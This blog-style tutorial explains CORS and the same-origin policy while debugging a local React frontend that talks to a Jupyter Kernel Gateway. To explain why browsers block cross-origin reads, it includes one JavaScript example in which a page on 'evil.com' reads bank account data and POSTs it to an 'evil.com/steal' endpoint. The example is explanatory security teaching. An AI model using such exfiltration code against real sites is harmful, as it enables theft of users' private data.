# CORS From First Principles: Why Your Browser Blocks Localhost

I'm taking an NLP course this semester. The assignments are interesting—build a Bayes sentiment classifier, implement n-gram language models, train neural networks. But scattered across separate Jupyter notebooks, they're impossible to compare.

I had questions: "How does a Bayes classifier handle feature extraction versus a neural network?" "What's different about the data preparation stages?" "How do training objectives differ across models?"

Static notebooks couldn't answer these questions. I needed to run code side-by-side, compare outputs, see the differences in action.

So I built an interactive viewer. React frontend displaying notebooks. Thebe library connecting to Jupyter kernels. Each assignment gets its own backend with specific dependencies—scikit-learn for Bayes, PyTorch for neural nets.

I started the frontend dev server: `npm run dev`. Listening on `http://localhost:5173`.

I started the Jupyter Kernel Gateway in Docker: `docker-compose up`. Listening on `http://localhost:8888`.

I loaded the app, clicked "Run" on a code cell:

```python
import sklearn
from sklearn.naive_bayes import MultinomialNB
print("Analyzing sentiment...")
```

The browser console exploded with red:

```
Access to fetch at 'http://localhost:8888/api/kernels' from origin
'http://localhost:5173' has been blocked by CORS policy: No
'Access-Control-Allow-Origin' header is present on the requested resource.
```

**Both services were running on localhost. Same machine. Same IP address. Why was my browser blocking my own code from talking to itself?**

This is when I learned that "localhost" doesn't mean what I thought it meant. And that CORS—Cross-Origin Resource Sharing—is one of the most important security mechanisms on the web[^1].

## What Is An Origin?

The error message said "from origin `http://localhost:5173`". What's an origin?

**An origin is the combination of three things**[^2]:

```
Origin = Scheme + Host + Port

Examples:
http://localhost:5173  → scheme: http, host: localhost, port: 5173
http://localhost:8888  → scheme: http, host: localhost, port: 8888
https://example.com    → scheme: https, host: example.com, port: 443 (implicit)
```

**The critical insight**: Two URLs with the same host but different ports are **different origins**.

My frontend and backend:
- Frontend: `http://localhost:5173` (Vite dev server)
- Backend: `http://localhost:8888` (Kernel Gateway in Docker)

Same host (`localhost`), different ports (5173 vs 8888). Therefore: **different origins**.

When JavaScript running on `localhost:5173` tries to fetch data from `localhost:8888`, that's a **cross-origin request**.

### Why Ports Matter

This seems arbitrary. Why do ports create origin boundaries?

**Security isolation**. Different services on the same machine need security boundaries between them[^3]. Consider:

- Port 5173: Your development app
- Port 8888: Your Jupyter backend
- Port 3000: Some other app you're running

Without port-based isolation, JavaScript from port 3000 could access port 8888 and execute arbitrary Python code in your Jupyter kernel. Even though both are "localhost," they're logically separate services with different security contexts.

**The browser enforces this separation by default**.

## The Same-Origin Policy: Why Blocking Exists

Imagine you're logged into your bank at `https://bank.com`. Your browser has a cookie that authenticates you. You can check your balance, transfer money, etc.

Now you visit `https://evil.com` in another tab. Some malicious JavaScript on that page tries to do this:

```javascript
// Malicious code running on evil.com
fetch('https://bank.com/api/account')
  .then(response => response.json())
  .then(data => {
    // Got your bank balance!
    console.log('Victim has $' + data.balance);

    // Send it to the attacker
    fetch('https://evil.com/steal', {
      method: 'POST',
      body: JSON.stringify(data)
    });
  });
```

**Without the same-origin policy, this would work**[^4]. The browser would:
1. Send the request to `bank.com` with your authentication cookie
2. Receive your account data
3. Let the JavaScript from `evil.com` read the response
4. Exfiltrate your data to the attacker

**Every website you visit could steal data from every other website you're logged into**.

### The Browser's Protection

The same-origin policy prevents this. Here's what actually happens:

```
JavaScript from evil.com:
  ↓
Browser: "You're from evil.com, trying to fetch bank.com"
  ↓
Browser: "Different origins. I'll send the request..."
  ↓
bank.com: "Here's the account data"
  ↓
Browser: "...but I won't let JavaScript read the response"
  ↓
JavaScript: ❌ Error (CORS blocked)
```

**Key point**: The request goes through. The server responds. But the browser blocks JavaScript from accessing the response[^5].

This is the default behavior for cross-origin requests. **Security by default**.

### The Legitimate Use Case

But what about my ML comparison tool? I control both origins:
- `localhost:5173` (my frontend)
- `localhost:8888` (my backend)

I **want** them to communicate. The same-origin policy is protecting me from myself.

**How do I tell the browser "this cross-origin request is safe"?**

## CORS: The Opt-In Mechanism

Cross-Origin Resource Sharing (CORS) is how servers explicitly allow cross-origin requests[^6].

**The server must opt in**. The browser won't let JavaScript read cross-origin responses unless the server says "I allow this origin to access my data."

Here's how it works:

### The CORS Handshake

**Step 1**: Browser sends the cross-origin request with an `Origin` header:

```http
GET /api/kernels HTTP/1.1
Host: localhost:8888
Origin: http://localhost:5173  ← Browser adds this automatically
```

The browser is telling the server: "This request is coming from JavaScript running on `http://localhost:5173`."

**Step 2**: Server responds with CORS headers:

```http
HTTP/1.1 200 OK
Access-Control-Allow-Origin: *  ← Server says "I allow this"
Content-Type: application/json

[{"id": "abc123", "name": "python3"}]
```

The server is telling the browser: "I allow any origin (`*`) to read this response."

**Step 3**: Browser checks the CORS header:

```
Browser: "Server sent Access-Control-Allow-Origin: *"
Browser: "The origin http://localhost:5173 is allowed"
Browser: "JavaScript can read the response ✓"
```

If the `Access-Control-Allow-Origin` header is **missing** or doesn't match:

```
Browser: "No valid Access-Control-Allow-Origin header"
Browser: "Blocking JavaScript from reading response ✗"
Console: "CORS policy blocked the request"
```

## CORS Headers Explained

The server uses several headers to control what's allowed. Here are the critical ones I needed for my Jupyter backend:

### `Access-Control-Allow-Origin`

**Who can access this resource?**

```http
Access-Control-Allow-Origin: *
```

`*` means "any origin can access this." Useful for development, **dangerous for production**[^7].

Better approach for production:

```http
Access-Control-Allow-Origin: http://localhost:5173
```

Only allow your specific frontend origin.

**Important**: You can only specify **one** origin or `*`. You can't list multiple origins in a single header. If you need multiple origins, your server must dynamically set the header based on the request's `Origin`.

### `Access-Control-Allow-Methods`

**Which HTTP verbs are allowed?**

```http
Access-Control-Allow-Methods: GET, POST, PUT, DELETE, OPTIONS
```

My Jupyter Kernel Gateway API needs:
- `GET` to list kernels
- `POST` to create new kernels
- `DELETE` to kill kernels
- `OPTIONS` for preflight checks (explained below)

### `Access-Control-Allow-Headers`

**Which headers can the request include?**

```http
Access-Control-Allow-Headers: Content-Type, Authorization
```

This tells the browser: "JavaScript can send requests with `Content-Type` and `Authorization` headers."

Why does this matter? Some headers are "safe" (like `Accept`), but others (like `Authorization`) require explicit permission.

### `Access-Control-Max-Age`

**How long can the browser cache these permissions?**

```http
Access-Control-Max-Age: 1728000
```

1,728,000 seconds = 20 days. The browser can cache the CORS permissions and won't need to check again for 20 days.

Reduces the number of preflight requests (explained next).

## Simple Requests vs Preflighted Requests

Not all cross-origin requests behave the same way. Some require an extra step: the **preflight request**.

### Simple Requests: Direct Access

Some requests are considered "simple" and don't need preflight[^8]:

**Criteria for a simple request**:
1. Method is `GET`, `HEAD`, or `POST`
2. Only "safe" headers (like `Accept`, `Accept-Language`, `Content-Language`)
3. `Content-Type` is `application/x-www-form-urlencoded`, `multipart/form-data`, or `text/plain`

Example simple request:

```javascript
fetch('http://localhost:8888/api/kernels')
```

This goes straight through:

```
Browser → GET /api/kernels
          Origin: http://localhost:5173
       → Server

Server → 200 OK
         Access-Control-Allow-Origin: *
         [kernel data]
      → Browser
```

One round trip. No preflight.

### Preflighted Requests: Permission Check First

Most modern API requests are **not** simple. They trigger a preflight check.

**Criteria that require preflight**:
- Method is `PUT`, `DELETE`, `PATCH`, etc.
- Custom headers (like `Authorization`)
- `Content-Type` is `application/json`

Example preflighted request:

```javascript
fetch('http://localhost:8888/api/kernels', {
  method: 'POST',
  headers: {
    'Content-Type': 'application/json'  // Triggers preflight!
  },
  body: JSON.stringify({ name: 'python3' })
})
```

This triggers a **two-step process**:

### The Preflight Dance

**Step 1: OPTIONS request (preflight)**

Before sending the actual `POST`, the browser asks for permission:

```http
OPTIONS /api/kernels HTTP/1.1
Host: localhost:8888
Origin: http://localhost:5173
Access-Control-Request-Method: POST
Access-Control-Request-Headers: content-type
```

The browser is asking: "Can I send a POST request with a `content-type` header from `localhost:5173`?"

**Step 2: Server grants permission**

```http
HTTP/1.1 204 No Content
Access-Control-Allow-Origin: *
Access-Control-Allow-Methods: GET, POST, DELETE, OPTIONS
Access-Control-Allow-Headers: content-type
Access-Control-Max-Age: 1728000
```

The server is saying: "Yes, POST is allowed. You can include `content-type`. Cache this permission for 20 days."

**Step 3: Actual request**

Now the browser sends the real request:

```http
POST /api/kernels HTTP/1.1
Host: localhost:8888
Origin: http://localhost:5173
Content-Type: application/json

{"name": "python3"}
```

**Step 4: Response with CORS**

```http
HTTP/1.1 200 OK
Access-Control-Allow-Origin: *
Content-Type: application/json

{"id": "abc123", "name": "python3"}
```

### Visualizing the Flow

```
Preflighted Request Timeline:

t=0ms:  Browser
          ↓ OPTIONS /api/kernels (preflight)
t=5ms:  Server
          ↓ 204 No Content (permissions granted)
t=10ms: Browser (checks permissions, they're OK)
          ↓ POST /api/kernels (actual request)
t=15ms: Server
          ↓ 200 OK (with data)
t=20ms: Browser (JavaScript can read response)
```

**Two round trips** instead of one. This is why `Access-Control-Max-Age` matters—cache the preflight result to avoid repeating it.

## Testing CORS in Your Environment

Let's verify CORS is working with actual requests.

### Test 1: Check CORS Headers

From your terminal:

```bash
curl -v http://localhost:8888/api/kernels \
  -H "Origin: http://localhost:5173"
```

Look for the response header:

```
< HTTP/1.1 200 OK
< Access-Control-Allow-Origin: *
< Content-Type: application/json
```

If you see `Access-Control-Allow-Origin`, CORS is configured.

If missing, the browser would block JavaScript from reading this response (even though curl receives it fine).

### Test 2: Preflight Request

Manually send an OPTIONS request:

```bash
curl -v -X OPTIONS http://localhost:8888/api/kernels \
  -H "Origin: http://localhost:5173" \
  -H "Access-Control-Request-Method: POST" \
  -H "Access-Control-Request-Headers: content-type"
```

Expected response:

```
< HTTP/1.1 204 No Content
< Access-Control-Allow-Origin: *
< Access-Control-Allow-Methods: GET, POST, DELETE, OPTIONS
< Access-Control-Allow-Headers: content-type
```

This is what the browser checks before sending your actual POST request.

### Test 3: Browser Console

Open your browser's dev tools (F12), go to the Network tab, and run:

```javascript
fetch('http://localhost:8888/api/kernels')
  .then(r => r.json())
  .then(data => console.log(data))
  .catch(err => console.error(err))
```

If CORS is configured correctly, you'll see:
1. Network tab shows 200 OK response
2. Console logs the kernel data

If CORS is broken, you'll see:
1. Network tab shows 200 OK (request succeeded!)
2. Console shows "CORS policy blocked" error (JavaScript can't read it)

**The request succeeds at the network level but fails at the JavaScript level**. This is the key confusion about CORS.

## What About WebSockets?

Everything I've explained works perfectly for HTTP requests. My frontend can now:
- `GET /api/kernels` (list kernels)
- `POST /api/kernels` (create kernel)
- `DELETE /api/kernels/{id}` (kill kernel)

But my ML comparison tool doesn't just need to manage kernels—it needs to **execute code**. That requires a WebSocket connection to `/api/kernels/{id}/channels`.

I added CORS headers. The OPTIONS requests succeeded. Everything looked correct.

But the moment my code tried to establish a WebSocket connection, I got:

```
WebSocket connection failed: Error during WebSocket handshake:
Unexpected response code: 403
```

**Why? I had CORS configured. What was different about WebSockets?**

That's where things get complicated. HTTP CORS and WebSocket CORS aren't quite the same thing. And CORS headers that work perfectly for HTTP requests can actually **corrupt** WebSocket connections.

**Coming next**: *When CORS Meets WebSockets: The 101 Response Problem*

---

## References

[^1]: Barth, A. (2011). "The Web Origin Concept." *RFC 6454*. IETF. Defines the origin concept and same-origin policy.

[^2]: Mozilla Developer Network. (2024). "Same-origin policy." *MDN Web Docs*. Comprehensive guide to origin boundaries and security.

[^3]: OWASP Foundation. (2024). "Cross-Site Request Forgery (CSRF) Prevention Cheat Sheet." Explains why origin-based security matters.

[^4]: Zalewski, M. (2012). *The Tangled Web: A Guide to Securing Modern Web Applications*. No Starch Press. Chapter 9 covers origin-based security.

[^5]: van Kesteren, A. (Ed.). (2020). "Cross-Origin Resource Sharing." *W3C Recommendation*. W3C. Official CORS specification.

[^6]: Grigorik, I. (2013). *High Performance Browser Networking*. O'Reilly Media. Chapter 14 explains CORS mechanism and performance implications.

[^7]: Mozilla Developer Network. (2024). "CORS Security Considerations." *MDN Web Docs*. Best practices for production CORS configuration.

[^8]: W3C. (2020). "CORS Protocol and Credentials." *Fetch Living Standard*. Defines simple requests vs preflighted requests.
